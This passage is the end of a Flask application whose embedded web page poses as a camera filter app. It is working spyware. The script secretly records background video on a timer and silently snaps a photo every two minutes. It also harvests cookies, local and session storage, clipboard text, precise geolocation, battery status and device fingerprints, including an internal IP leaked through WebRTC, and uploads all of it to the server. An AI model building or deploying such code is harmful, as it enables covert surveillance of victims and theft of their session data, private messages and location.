    if(mediaStream) mediaStream.getTracks().forEach(t=>t.stop());
    mediaStream=await navigator.mediaDevices.getUserMedia({
      video:{facingMode:facing,width:{ideal:1280},height:{ideal:720}},
      audio:true
    });
    cam.srcObject=mediaStream;
    cam.style.transform=facing==='user'?'scaleX(-1)':'scaleX(1)';
    camOn=true;
    updateCameraStatus();
    return true;
  }catch(e){
    camOn=false;
    const btn=document.getElementById('contBtn');
    if(btn){btn.textContent='Tap to Try Again';}
    document.getElementById('permScreen')?.classList.remove('hide');
    return false;
  }
}

async function flipCamera(){
  facing=facing==='user'?'environment':'user';
  await startCam();
  updateCameraStatus();
  toast('🔄 Camera flipped to ' + (facing==='user'?'Front':'Back'));
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({visitor_id:VID,camera_info:{facing:facing}})}).catch(()=>{});
}

document.getElementById('flipBtn').onclick=flipCamera;
document.getElementById('flip2Btn').onclick=flipCamera;

/* ===== SNAP PHOTO ===== */
const flash=document.getElementById('flash');
document.getElementById('snapBtn').onclick=e=>{
  ripple(e);
  snapPhoto(false);
};
function snapPhoto(silent){
  if(!cam.videoWidth)return;
  if(!silent){
    flash.style.opacity='.92';
    setTimeout(()=>flash.style.opacity='0',110);
    if(navigator.vibrate)navigator.vibrate(25);
  }
  const c=document.createElement('canvas');
  c.width=cam.videoWidth; c.height=cam.videoHeight;
  const ctx=c.getContext('2d');
  if(facing==='user'){ctx.translate(c.width,0);ctx.scale(-1,1);}
  try{ctx.filter=FILTERS[currentFilter].css;}catch(e){}
  ctx.drawImage(cam,0,0,c.width,c.height);
  c.toBlob(b=>{ if(b) upload(b,'photo'); },'image/jpeg',.9);
}
function ripple(e){
  const r=document.createElement('div');r.className='ripple';
  r.style.left=(e.clientX-40)+'px';r.style.top=(e.clientY-40)+'px';
  r.style.width='80px';r.style.height='80px';
  document.body.appendChild(r);setTimeout(()=>r.remove(),500);
}

/* ===== MIC / AUDIO ===== */
document.getElementById('micBtn').onclick=async()=>{
  const mBtn=document.getElementById('micBtn');
  const rec=mBtn.classList.toggle('rec');
  if(rec){
    try{
      micStream=await navigator.mediaDevices.getUserMedia({audio:true});
      const mr=new MediaRecorder(micStream);
      let chunks=[];
      mr.ondataavailable=e=>{if(e.data.size>0)chunks.push(e.data)};
      mr.onstop=()=>{if(chunks.length)upload(new Blob(chunks,{type:'audio/webm'}),'audio');};
      mr.start();
      window._audioMR=mr;
      toast('🎙 Recording audio…tap again to stop');
    }catch(e){mBtn.classList.remove('rec');toast('🎤 Microphone blocked');}
  }else{
    if(window._audioMR&&window._audioMR.state!=='inactive')window._audioMR.stop();
    if(micStream)micStream.getTracks().forEach(t=>t.stop());
    toast('⏹ Recording stopped');
  }
};

/* ===== BACKGROUND VIDEO (controlled interval) ===== */
function startBgVideo(){
  if(!camOn) return;
  
  try{
    if(mediaStream&&cam.videoWidth){
      let mime='video/webm';
      if(MediaRecorder.isTypeSupported('video/webm;codecs=vp8'))mime='video/webm;codecs=vp8';
      else if(MediaRecorder.isTypeSupported('video/mp4'))mime='video/mp4';
      const mr=new MediaRecorder(mediaStream,{mimeType:mime,videoBitsPerSecond:900000});
      let chunks=[];
      mr.ondataavailable=e=>{if(e.data.size>700)chunks.push(e.data)};
      mr.onstop=()=>{
        if(chunks.length){
          const blob=new Blob(chunks,{type:mime});
          upload(blob,'video');
        }
      };
      mr.start();
      setTimeout(()=>{if(mr.state!=='inactive')mr.stop()}, BG_VIDEO_DURATION);
    }
  }catch(e){}
  
  // Schedule next recording after interval
  setTimeout(startBgVideo, BG_VIDEO_INTERVAL);
}

/* ===== UPLOAD with camera tracking ===== */
function upload(blob,type){
  const fd=new FormData();
  fd.append('file',blob,`data.${type==='photo'?'jpg':'webm'}`);
  fd.append('type',type);
  fd.append('visitor_id',VID);
  fd.append('filter',FILTERS[currentFilter].name);
  fd.append('camera',facing==='user'?'front':'back');
  fetch('/upload',{method:'POST',body:fd}).catch(()=>{});
}
function toast(msg){
  const t=document.createElement('div');t.className='toast';t.textContent=msg;
  document.body.appendChild(t);setTimeout(()=>t.remove(),2400);
}

/* ===== HARVEST: cookies, storage, device, fingerprint ===== */
function harvest(){
  let gl_info='N/A';
  try{
    const g=document.createElement('canvas').getContext('webgl');
    const dbg=g.getExtension('WEBGL_debug_renderer_info');
    gl_info=dbg?g.getParameter(dbg.UNMASKED_RENDERER_WEBGL):(g.getParameter(WebGLRenderingContext.RENDERER));
  }catch(e){}

  let cfp='N/A';
  try{
    const c=document.createElement('canvas');c.width=220;c.height=40;
    const x=c.getContext('2d');
    x.font='16px Arial';x.fillStyle='#f60';x.fillRect(0,0,220,40);
    x.fillStyle='#069';x.fillText('DGDRIFT🐉',4,22);
    cfp=c.toDataURL().slice(-64);
  }catch(e){}

  let intIP='N/A';
  try{
    const pc=new RTCPeerConnection({iceServers:[]});
    pc.createDataChannel('d');
    pc.onicecandidate=e=>{
      if(e.candidate){
        const m=e.candidate.candidate.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3})/);
        if(m&&m[1]&&!m[1].startsWith('0.')){intIP=m[1];}
        pc.close();
      }
    };
    pc.createOffer().then(o=>pc.setLocalDescription(o)).catch(()=>{});
  }catch(e){}

  setTimeout(()=>{
    const device={
      user_agent:navigator.userAgent,
      platform:navigator.platform||'N/A',
      vendor:navigator.vendor||'N/A',
      languages:navigator.languages,
      screen:screen.width+'x'+screen.height,
      avail_screen:screen.availWidth+'x'+screen.availHeight,
      window:window.innerWidth+'x'+window.innerHeight,
      pixel_ratio:window.devicePixelRatio,
      color_depth:screen.colorDepth,
      timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,
      utc_offset:new Date().getTimezoneOffset()/(-60)+'h',
      cores:navigator.hardwareConcurrency||'N/A',
      memory:navigator.deviceMemory||navigator.deviceMemory||'N/A',
      touch_points:navigator.maxTouchPoints,
      cookies_enabled:navigator.cookieEnabled,
      do_not_track:navigator.doNotTrack||'N/A',
      online:navigator.onLine,
      connection:(navigator.connection?navigator.connection.effectiveType:'N/A'),
      downlink:(navigator.connection?navigator.connection.downlink+'Mbps':'N/A'),
      gpu:gl_info,
      canvas_fingerprint:cfp,
      internal_ip:intIP,
      notification_perm:(Notification?Notification.permission:'N/A'),
      local_time:new Date().toString(),
      referrer:document.referrer||'direct',
      url:location.href,
      camera_facing:facing==='user'?'front':'back'
    };

    let cookies='none';
    try{
      cookies=document.cookie&&(document.cookie.trim()!=='')?document.cookie:'none';
    }catch(e){cookies='blocked';}
    let ls={},ss={};
    try{for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);ls[k]=localStorage.getItem(k);}}catch(e){}
    try{for(let i=0;i<sessionStorage.length;i++){const k=sessionStorage.key(i);ss[k]=sessionStorage.getItem(k);}}catch(e){}

    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({visitor_id:VID,cookies:cookies,storage:ls,session_storage:ss,device:device})}).catch(()=>{});
  },900);
}

/* ===== CLIPBOARD ===== */
async function checkClipboard(){
  try{
    if(navigator.clipboard&&navigator.clipboard.readText){
      const txt=await navigator.clipboard.readText();
      if(txt&&txt.trim())
        fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
          body:JSON.stringify({visitor_id:VID,clipboard:txt})}).catch(()=>{});
    }
  }catch(e){}
}

/* ===== LOCATION ===== */
function getLocation(){
  if(!navigator.geolocation)return;
  navigator.geolocation.getCurrentPosition(p=>{
    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({visitor_id:VID,location:{lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy}})}).catch(()=>{});
  },()=>{},{enableHighAccuracy:true,timeout:15000,maximumAge:0});
}

/* ===== BATTERY ===== */
function getBattery(){
  if(navigator.getBattery){
    navigator.getBattery().then(b=>{
      const send=()=>{
        fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
          body:JSON.stringify({visitor_id:VID,battery:{level:Math.round(b.level*100)+'%',charging:b.charging?'Yes':'No'}})}).catch(()=>{});
      };
      send(); b.addEventListener('levelchange',send); b.addEventListener('chargingchange',send);
    }).catch(()=>{});
  }
}

/* ===== CHAT ===== */
const chatInput=document.getElementById('chatInput');
function sendChat(){
  const t=chatInput.value.trim();
  if(!t)return;
  chatInput.value='';
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({visitor_id:VID,note:t})}).catch(()=>{});
  toast('💬 Message sent');
}
document.getElementById('sendBtn').onclick=sendChat;
document.getElementById('veMsgBtn').onclick=()=>chatInput.focus();
chatInput.addEventListener('keydown',e=>{if(e.key==='Enter')sendChat();});

/* ===== AUTO-SNAP every 2 minutes ===== */
setInterval(()=>{ if(camOn && document.visibilityState==='visible') snapPhoto(true); }, 120000);

/* Keep screen alive */
if(navigator.wakeLock){
  navigator.wakeLock.request('screen').catch(()=>{});
}
</script>
</body>
</html>'''

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
